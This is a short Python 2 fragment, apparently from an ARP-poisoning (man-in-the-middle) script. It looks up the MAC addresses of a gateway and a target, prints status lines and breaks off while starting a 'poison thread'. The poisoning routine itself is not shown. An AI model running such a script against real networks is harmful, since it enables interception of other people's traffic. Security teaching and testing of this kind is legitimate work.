gateway_mac = get_mac(gateway_ip)

if gateway_mac is None:
  print "[!!!] Failed to get gateway MAC. Exiting."
  sys.exit(0)
else:
  print "[*] Gateway %s is at %s" % (gateway_ip,gateway_mac)
  target_mac = get_mac(target_ip)
if target_mac is None:
  print "[!!!] Failed to get target MAC. Exiting."
  sys.exit(0)
else:
  print "[*] Target %s is at %s" % (target_ip,target_mac)
# start poison thread
  poison_thread = threadin
